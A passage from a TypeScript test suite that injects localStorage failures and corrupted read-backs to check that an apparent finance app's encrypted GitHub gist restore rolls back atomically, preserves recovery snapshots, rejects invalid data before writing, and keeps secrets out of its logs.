              if (k === 'pro_stock') corruptStockReadOnce = true;
              readBackWrites.push(k);
              return origSet(k, v);
            };
            ls.getItem = (k: string) => {
              if (k === 'pro_stock' && corruptStockReadOnce) {
                corruptStockReadOnce = false; // inject corrupted read-back only once during Phase B verification
                return JSON.stringify([{ id: 'CORRUPTED_STORAGE_READBACK' }]);
              }
              return origGet(k);
            };
          }
        }
      );
      mismatchDom.toasts.length = 0;
      const mismatchOk = await mismatchDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const mismatchOutcome = mismatchDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
      assert(
        mismatchOk === false &&
        mismatchOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        mismatchOutcome?.failedKey === 'pro_stock' &&
        !readBackWrites.includes('pro_accounts') &&
        mismatchDom.storage.get('pro_transactions') === edgeOriginals.jsonTx &&
        !mismatchDom.storage.has('pro_stock') &&
        JSON.parse(mismatchDom.storage.get('forecaster_github_sync_config') || '{}').lastSync === origLastSync &&
        !mismatchDom.toasts.some(t => t.variant === 'success'),
        'AtomicGitHub 17.5c: Read-back verification mismatch catches storage corruption before remaining commits and rolls back cleanly'
      );

      // 17.5d Rollback failure -> RESTORE_FAILED_RECOVERY_REQUIRED with explicit warning and intact recovery artifact
      let txWrittenCount = 0;
      const rbFailDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          pro_transactions: edgeOriginals.jsonTx,
          // pro_stock absent -> written in Phase B, then removeItem blocked during Phase C
          pro_accounts: edgeOriginals.emptyAccounts
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            const origRemove = ls.removeItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'pro_transactions') {
                txWrittenCount++;
                if (txWrittenCount >= 2) {
                  throw new Error('SecurityError: storage locked during rollback write');
                }
              }
              if (k === 'pro_accounts') {
                throw new Error('QuotaExceededError: failure triggering rollback');
              }
              return origSet(k, v);
            };
            ls.removeItem = (k: string) => {
              if (k === 'pro_stock') {
                throw new Error('SecurityError: removeItem blocked during rollback');
              }
              return origRemove(k);
            };
          }
        }
      );
      rbFailDom.toasts.length = 0;
      const rbFailOk = await rbFailDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const rbOutcome = rbFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
      const rbBannerText = rbFailDom.getOrCreateEl('gh-sync-snapshot-banner', 'div').textContent;
      const rbRecoverySnap = rbFailDom.sandbox.window.ForecasterGitHubSync.getPreRestoreRecoverySnapshot();
      const rbLogsStr = JSON.stringify(rbFailDom.consoleLogs);

      assert(
        rbFailOk === false &&
        rbOutcome?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        rbOutcome?.rolledBack === false &&
        Array.isArray(rbOutcome?.rollbackFailures) &&
        rbOutcome.rollbackFailures.some((f: any) => f.storageKey === 'pro_transactions') &&
        rbOutcome.rollbackFailures.some((f: any) => f.storageKey === 'pro_stock') &&
        rbOutcome.message.includes('CRITICAL RECOVERY REQUIRED') &&
        rbOutcome.message.includes('Do NOT continue normal data operations until workspace recovery is completed') &&
        rbBannerText.includes('CRITICAL RECOVERY REQUIRED') &&
        rbFailDom.toasts.some(t => t.variant === 'error' && t.msg.includes('CRITICAL RECOVERY REQUIRED')) &&
        !rbFailDom.toasts.some(t => t.variant === 'success') &&
        JSON.parse(rbFailDom.storage.get('forecaster_github_sync_config') || '{}').lastSync === origLastSync &&
        !!rbRecoverySnap &&
        rbRecoverySnap.originals.find((o: any) => o.storageKey === 'pro_transactions')?.rawValue === edgeOriginals.jsonTx &&
        rbRecoverySnap.originals.find((o: any) => o.storageKey === 'pro_stock')?.existed === false &&
        !rbLogsStr.includes('tx_orig_keep') &&
        !rbLogsStr.includes(sessionPatSecret),
        'AtomicGitHub 17.5d: Failed rollback reports RESTORE_FAILED_RECOVERY_REQUIRED, warns against normal operations, keeps recovery artifact intact, and leaks zero raw records/secrets'
      );

      // 17.5e Recovery preparation failures (staging quota error & active promotion quota error) preserve prior valid recovery snapshot and touch ZERO datasets
      const priorRecoverySentinel = JSON.stringify({
        format: 'forecaster-pro-github-pre-restore-recovery',
        version: 1,
        createdAt: '2026-11-20T00:00:00.000Z',
        targetId: 'gist:prior_sentinel',
        affectedKeys: ['pro_transactions'],
        originals: [{ storageKey: 'pro_transactions', existed: true, rawValue: '[{"id":"tx_prior_sentinel"}]' }]
      });

      for (const failRecoveryKey of [
        'forecaster_github_pre_restore_recovery_staging_v1',
        'forecaster_github_pre_restore_recovery_v1'
      ] as const) {
        const datasetWritesDuringPrepFail: string[] = [];
        const prepQuotaDom = createAtomicTestEnv(
          {
            forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
            forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
            pro_transactions: edgeOriginals.jsonTx
          },
          {
            remoteContent: atomicEncryptedRemote,
            storageHooks: (ls) => {
              const origSet = ls.setItem;
              ls.setItem = (k: string, v: string) => {
                if (k === failRecoveryKey) {
                  throw new Error(`QuotaExceededError on ${failRecoveryKey}`);
                }
                if (k.startsWith('pro_')) {
                  datasetWritesDuringPrepFail.push(k);
                }
                return origSet(k, v);
              };
            }
          }
        );

        const prepOk = await prepQuotaDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
          passphrase: strongPass,
          skipReload: true
        });
        const prepOutcome = prepQuotaDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
        assert(
          prepOk === false &&
          prepOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
          prepOutcome?.datasetsTouched === false &&
          datasetWritesDuringPrepFail.length === 0 &&
          prepQuotaDom.storage.get('pro_transactions') === edgeOriginals.jsonTx &&
          prepQuotaDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel,
          `AtomicGitHub 17.5e (${failRecoveryKey}): Recovery prep quota failure aborts cleanly, preserves prior valid recovery artifact, and performs zero dataset writes`
        );
      }

      // 17.5f Schema, NaN, undefined, malformed JSON & corrupt stage rejection BEFORE any dataset write
      const validationWritesLog: string[] = [];
      const valDom = createAtomicTestEnv(
        { pro_transactions: edgeOriginals.jsonTx },
        {
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k.startsWith('pro_')) validationWritesLog.push(k);
              return origSet(k, v);
            };
          }
        }
      );
      const badPayloads: Array<[string, any, Record<string, any>?]> = [
        ['empty object', {}],
        ['budgetLimits null only', { budgetLimits: null }],
        ['wrong collection type', { transactions: { notAnArray: true } }],
        ['explicit undefined field', { transactions: undefined }],
        ['NaN financial value', { transactions: [{ id: 'bad_nan', amount: NaN }] }],
        ['Infinity financial value', { transactions: [{ id: 'bad_inf', amount: Infinity }] }],
        ['malformed staged JSON override', { transactions: [{ id: 'ok' }] }, { _overrideStagedSerialized: { pro_transactions: '{broken-json' } }]
      ];
      let rejectedBadCount = 0;
      for (const [, badSnap, extraOpts] of badPayloads) {
        const res = valDom.sandbox.window.ForecasterGitHubSync.applySnapshotAtomic(badSnap, extraOpts);
        if (res.ok === false && res.status === 'RESTORE_FAILED_ROLLED_BACK' && res.datasetsTouched === false) {
          rejectedBadCount++;
        }
      }

      // Remote malformed JSON via pullFromGitHub also leaves local data untouched
      const malformedRemoteDom = createAtomicTestEnv(
        { pro_transactions: edgeOriginals.jsonTx },
        { remoteContent: '{malformed-remote-json' }
      );
      const malformedPullOk = await malformedRemoteDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });

      assert(
        rejectedBadCount === badPayloads.length &&
        validationWritesLog.length === 0 &&
        valDom.storage.get('pro_transactions') === edgeOriginals.jsonTx &&
        malformedPullOk === false &&
        malformedRemoteDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5f: Invalid schemas, missing/wrong-typed datasets, NaN/Infinity, corrupted stages, and malformed remote JSON are all rejected before any local write'
      );

      // 17.5g Blocked localStorage handling + confirmed legacy snapshot atomic restore
      const blockedStorageDom = createAtomicTestEnv({ pro_transactions: edgeOriginals.jsonTx });
      blockedStorageDom.sandbox.localStorage.getItem = () => {
        throw new Error('SecurityError: localStorage access denied');
      };
      const blockedOutcome = blockedStorageDom.sandbox.window.ForecasterGitHubSync.applySnapshotAtomic({
        transactions: [{ id: 'tx_blocked_target' }]
      });
      assert(
        blockedOutcome.ok === false &&
        blockedOutcome.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        blockedOutcome.datasetsTouched === false &&
        blockedStorageDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5g: Blocked/unavailable localStorage is caught cleanly in Phase A without partial writes or unhandled exceptions'
      );

      // 17.5i Issue A: Pre-existing staging recovery artifact preservation across staging write/verify/promotion failures
      const validPriorStagingSentinel = JSON.stringify({
        format: 'forecaster-pro-github-pre-restore-recovery',
        version: 1,
        createdAt: '2026-11-19T12:00:00.000Z',
        targetId: 'gist:prior_staging_sentinel',
        affectedKeys: ['pro_transactions'],
        originals: [{ storageKey: 'pro_transactions', existed: true, rawValue: '[{"id":"tx_staging_sentinel"}]' }]
      });

      // A1: Valid prior staging artifact remains byte-for-byte unchanged on staging write failure
      const stgWriteFailDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          forecaster_github_pre_restore_recovery_staging_v1: validPriorStagingSentinel,
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                throw new Error('QuotaExceededError on staging overwrite');
              }
              return origSet(k, v);
            };
          }
        }
      );
      const stgWriteFailOk = await stgWriteFailDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        stgWriteFailOk === false &&
        stgWriteFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        stgWriteFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.datasetsTouched === false &&
        stgWriteFailDom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') === validPriorStagingSentinel &&
        stgWriteFailDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
        stgWriteFailDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A1: Prior valid staging artifact remains byte-for-byte intact when staging write fails'
      );

      // A2: Staging write followed by read-back mismatch restores exact prior staging state (both valid JSON and raw legacy/malformed strings verbatim)
      for (const priorStagingCase of [
        ['valid_prior_staging', validPriorStagingSentinel],
        ['malformed_legacy_staging', 'MALFORMED_LEGACY_STAGING_RAW_TEXT\nkeep_exact']
      ] as const) {
        let injectBadStagingRead = false;
        const stgVerifyFailDom = createAtomicTestEnv(
          {
            forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
            forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
            forecaster_github_pre_restore_recovery_staging_v1: priorStagingCase[1],
            pro_transactions: edgeOriginals.jsonTx
          },
          {
            remoteContent: atomicEncryptedRemote,
            storageHooks: (ls) => {
              const origSet = ls.setItem;
              const origGet = ls.getItem;
              let writes = 0;
              ls.setItem = (k: string, v: string) => {
                if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                  writes++;
                  if (writes === 1) injectBadStagingRead = true;
                }
                return origSet(k, v);
              };
              ls.getItem = (k: string) => {
                if (k === 'forecaster_github_pre_restore_recovery_staging_v1' && injectBadStagingRead) {
                  injectBadStagingRead = false;
                  return '{"corrupted":"staging-readback"}';
                }
                return origGet(k);
              };
            }
          }
        );
        const stgVerifyFailOk = await stgVerifyFailDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
          passphrase: strongPass,
          skipReload: true
        });
        assert(
          stgVerifyFailOk === false &&
          stgVerifyFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
          stgVerifyFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.datasetsTouched === false &&
          stgVerifyFailDom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') === priorStagingCase[1] &&
          stgVerifyFailDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
          stgVerifyFailDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
          `AtomicGitHub 17.5i-A2 (${priorStagingCase[0]}): Staging read-back mismatch restores prior staging state verbatim without normalizing`
        );
      }

      // A3: Staging restoration failure itself returns RESTORE_FAILED_RECOVERY_REQUIRED
      let injectBadStagingOnceA3 = false;
      let stagingSetCountA3 = 0;
      const stgRestoreFailDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          forecaster_github_pre_restore_recovery_staging_v1: validPriorStagingSentinel,
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            const origGet = ls.getItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                stagingSetCountA3++;
                if (stagingSetCountA3 === 1) {
                  injectBadStagingOnceA3 = true;
                  return origSet(k, v);
                }
                throw new Error('SecurityError: unable to restore prior staging artifact');
              }
              return origSet(k, v);
            };
            ls.getItem = (k: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1' && injectBadStagingOnceA3) {
                injectBadStagingOnceA3 = false;
                return '{"corrupted":"staging-readback-fail"}';
              }
              return origGet(k);
            };
          }
        }
      );
      const stgRestoreFailOk = await stgRestoreFailDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        stgRestoreFailOk === false &&
        stgRestoreFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        stgRestoreFailDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.datasetsTouched === false &&
        stgRestoreFailDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
        stgRestoreFailDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A3: Failure to restore staging state after failed staging check returns RESTORE_FAILED_RECOVERY_REQUIRED'
      );

      // A4: Active promotion failure handling (absent staging + valid active -> staging remains absent; absent staging + absent active -> verified staging retained!)
      let corruptActiveReadOnce = false;
      const promoAbsentStgValidActDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          // staging key deliberately ABSENT
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            const origGet = ls.getItem;
            let activeSets = 0;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                activeSets++;
                if (activeSets === 1) corruptActiveReadOnce = true;
              }
              return origSet(k, v);
            };
            ls.getItem = (k: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_v1' && corruptActiveReadOnce) {
                corruptActiveReadOnce = false;
                return '{"corrupted":"active-readback"}';
              }
              return origGet(k);
            };
          }
        }
      );
      const promoAbsentOk = await promoAbsentStgValidActDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        promoAbsentOk === false &&
        promoAbsentStgValidActDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        promoAbsentStgValidActDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
        !promoAbsentStgValidActDom.storage.has('forecaster_github_pre_restore_recovery_staging_v1') &&
        promoAbsentStgValidActDom.sandbox.localStorage.getItem('forecaster_github_pre_restore_recovery_staging_v1') === null &&
        promoAbsentStgValidActDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A4a: Active promotion failure restores valid active copy and keeps previously absent staging key absent'
      );

      // A4b: When NO prior active recovery artifact exists and promotion fails, retain the new verified staging copy (never destroy the only usable recovery path!)
      const promoOnlyCopyDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          // BOTH active and staging keys absent initially
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                throw new Error('QuotaExceededError on active promotion with no prior active copy');
              }
              return origSet(k, v);
            };
          }
        }
      );
      const promoOnlyOk = await promoOnlyCopyDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const retainedStagingRaw = promoOnlyCopyDom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') || '';
      const retainedStagingParsed = retainedStagingRaw ? JSON.parse(retainedStagingRaw) : null;
      assert(
        promoOnlyOk === false &&
        promoOnlyCopyDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        !promoOnlyCopyDom.storage.has('forecaster_github_pre_restore_recovery_v1') &&
        retainedStagingParsed?.format === 'forecaster-pro-github-pre-restore-recovery' &&
        Array.isArray(retainedStagingParsed?.originals) &&
        retainedStagingParsed.originals.length === 11 &&
        promoOnlyCopyDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A4b: Preserves new verified staging copy when active promotion fails and no valid active copy exists'
      );

      // A4c: When both valid active and valid staging exist and active promotion fails, both are restored/preserved accurately
      const promoBothValidDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          forecaster_github_pre_restore_recovery_staging_v1: validPriorStagingSentinel,
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                throw new Error('QuotaExceededError on active promotion');
              }
              return origSet(k, v);
            };
          }
        }
      );
      const promoBothOk = await promoBothValidDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        promoBothOk === false &&
        promoBothValidDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        promoBothValidDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
        promoBothValidDom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') === validPriorStagingSentinel &&
        promoBothValidDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A4c: Restores both prior valid active and staging artifacts when active promotion fails'
      );

      // A5: Verified staging artifact retained when original active restoration fails (absent prior staging, valid prior active)
      let capturedNewStagedA5 = '';
      let activeWriteCountA5 = 0;
      let stagingRemoveCalledA5 = false;
      const a5Dom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          // staging key deliberately ABSENT initially
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            const origRemove = ls.removeItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                capturedNewStagedA5 = v;
                return origSet(k, v);
              }
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                activeWriteCountA5++;
                if (activeWriteCountA5 === 1) {
                  // Simulate active promotion writing corrupted bytes
                  return origSet(k, '{"corrupted":"active-promo-failed"}');
                }
                // Simulate restoring original active key failing on write
                throw new Error('SecurityError: unable to restore original active recovery artifact');
              }
              return origSet(k, v);
            };
            ls.removeItem = (k: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                stagingRemoveCalledA5 = true;
              }
              return origRemove(k);
            };
          }
        }
      );
      const origWinTxRefA5 = [{ id: 'win_tx_orig_a5' }];
      a5Dom.sandbox.window.transactions = origWinTxRefA5;

      const a5Ok = await a5Dom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const a5Outcome = a5Dom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
      assert(
        a5Ok === false &&
        a5Outcome?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        a5Outcome?.datasetsTouched === false &&
        a5Outcome?.rolledBack === false &&
        a5Outcome?.rollbackFailures?.some((f: any) => f.storageKey === 'forecaster_github_pre_restore_recovery_v1') &&
        !stagingRemoveCalledA5 &&
        capturedNewStagedA5.length > 0 &&
        a5Dom.storage.has('forecaster_github_pre_restore_recovery_staging_v1') &&
        a5Dom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') === capturedNewStagedA5 &&
        a5Dom.storage.get('pro_transactions') === edgeOriginals.jsonTx &&
        a5Dom.sandbox.window.transactions === origWinTxRefA5,
        'AtomicGitHub 17.5i-A5: Verified staging artifact is retained byte-for-byte unchanged when original active restoration fails (RESTORE_FAILED_RECOVERY_REQUIRED, datasetsTouched=false)'
      );

      // A5b: When prior active restoration fails and prior staging held a malformed legacy string, preserve the new verified staging artifact (do NOT overwrite with malformed string)
      const malformedLegacyStagingStr = 'LEGACY_MALFORMED_STAGING_KEEP_ONLY_WHEN_ACTIVE_VERIFIED\nraw';
      let capturedNewStagedA5b = '';
      let activeWriteCountA5b = 0;
      const a5bDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          forecaster_github_pre_restore_recovery_staging_v1: malformedLegacyStagingStr,
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                capturedNewStagedA5b = v;
                return origSet(k, v);
              }
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                activeWriteCountA5b++;
                if (activeWriteCountA5b === 1) {
                  return origSet(k, '{"corrupted":"active-promo-failed"}');
                }
                throw new Error('SecurityError: active restore blocked');
              }
              return origSet(k, v);
            };
          }
        }
      );
      const a5bOk = await a5bDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        a5bOk === false &&
        a5bDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        a5bDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.datasetsTouched === false &&
        capturedNewStagedA5b.length > 0 &&
        a5bDom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') === capturedNewStagedA5b &&
        a5bDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A5b: Unverified active state never overwrites new verified staging copy with malformed prior staging data'
      );

      // A5c: Currently verified active artifact permits exact verbatim restoration of malformed prior staging string on active promotion failure
      const a5cDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          forecaster_github_pre_restore_recovery_staging_v1: malformedLegacyStagingStr,
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                throw new Error('QuotaExceededError: active promotion rejected leaving valid prior active intact');
              }
              return origSet(k, v);
            };
          }
        }
      );
      const a5cOk = await a5cDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        a5cOk === false &&
        a5cDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        a5cDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.datasetsTouched === false &&
        a5cDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
        a5cDom.storage.get('forecaster_github_pre_restore_recovery_staging_v1') === malformedLegacyStagingStr &&
        a5cDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A5c: Currently verified active artifact safely authorizes exact byte-for-byte restoration of malformed legacy staging string'
      );

      // A5d: Verified active intact + restoring prior staging fails -> RESTORE_FAILED_RECOVERY_REQUIRED while keeping valid active copy intact
      let stagingWriteCountA5d = 0;
      const a5dDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          forecaster_github_pre_restore_recovery_v1: priorRecoverySentinel,
          forecaster_github_pre_restore_recovery_staging_v1: malformedLegacyStagingStr,
          pro_transactions: edgeOriginals.jsonTx
        },
        {
          remoteContent: atomicEncryptedRemote,
          storageHooks: (ls) => {
            const origSet = ls.setItem;
            ls.setItem = (k: string, v: string) => {
              if (k === 'forecaster_github_pre_restore_recovery_staging_v1') {
                stagingWriteCountA5d++;
                if (stagingWriteCountA5d === 1) return origSet(k, v);
                throw new Error('SecurityError: staging restoration blocked');
              }
              if (k === 'forecaster_github_pre_restore_recovery_v1') {
                throw new Error('QuotaExceededError: active promotion blocked');
              }
              return origSet(k, v);
            };
          }
        }
      );
      const a5dOk = await a5dDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      assert(
        a5dOk === false &&
        a5dDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.status === 'RESTORE_FAILED_RECOVERY_REQUIRED' &&
        a5dDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.datasetsTouched === false &&
        a5dDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome?.rollbackFailures?.some((f: any) => f.storageKey === 'forecaster_github_pre_restore_recovery_staging_v1') &&
        a5dDom.storage.get('forecaster_github_pre_restore_recovery_v1') === priorRecoverySentinel &&
        a5dDom.storage.get('pro_transactions') === edgeOriginals.jsonTx,
        'AtomicGitHub 17.5i-A5d: Failed staging restoration when active is verified returns RESTORE_FAILED_RECOVERY_REQUIRED and keeps valid active copy intact'
      );

      // 17.5j Issue B: In-memory reference update exception safety & rollback verification
      // B1: Throwing setter on window.accounts triggers full localStorage rollback + restores earlier window.* refs -> RESTORE_FAILED_ROLLED_BACK
      const inMemRollbackDom = createAtomicTestEnv(
        {
          forecaster_github_sync_config: JSON.stringify({ mode: 'gist', gistId: 'gist_atomic_1', lastSync: origLastSync }),
          pro_transactions: edgeOriginals.jsonTx,
          // pro_stock ABSENT
          pro_accounts: edgeOriginals.emptyAccounts,
          pro_pharmacy: edgeOriginals.nonJsonPharmacy
        },
        { remoteContent: atomicEncryptedRemote }
      );
      const origWinTxRef = [{ id: 'win_tx_orig_b1' }];
      const origWinPharmRef = [{ id: 'win_pharm_orig_b1' }];
      const origWinAccountsRef = [{ id: 'win_acc_orig_b1' }];
      inMemRollbackDom.sandbox.window.transactions = origWinTxRef;
      inMemRollbackDom.sandbox.window.pharmacyData = origWinPharmRef;
      delete inMemRollbackDom.sandbox.window.stockData;
      Object.defineProperty(inMemRollbackDom.sandbox.window, 'accounts', {
        configurable: true,
        enumerable: true,
        get() { return origWinAccountsRef; },
        set() { throw new Error('Simulated in-memory accounts setter error'); }
      });
      inMemRollbackDom.toasts.length = 0;

      const inMemOkB1 = await inMemRollbackDom.sandbox.window.ForecasterGitHubSync.pullFromGitHub({
        passphrase: strongPass,
        skipReload: true
      });
      const inMemOutcomeB1 = inMemRollbackDom.sandbox.window.ForecasterGitHubSync._lastRestoreOutcome;
      assert(
        inMemOkB1 === false &&
        inMemOutcomeB1?.status === 'RESTORE_FAILED_ROLLED_BACK' &&
        inMemOutcomeB1?.rolledBack === true &&
        inMemRollbackDom.storage.get('pro_transactions') === edgeOriginals.jsonTx &&
        !inMemRollbackDom.storage.has('pro_stock') &&
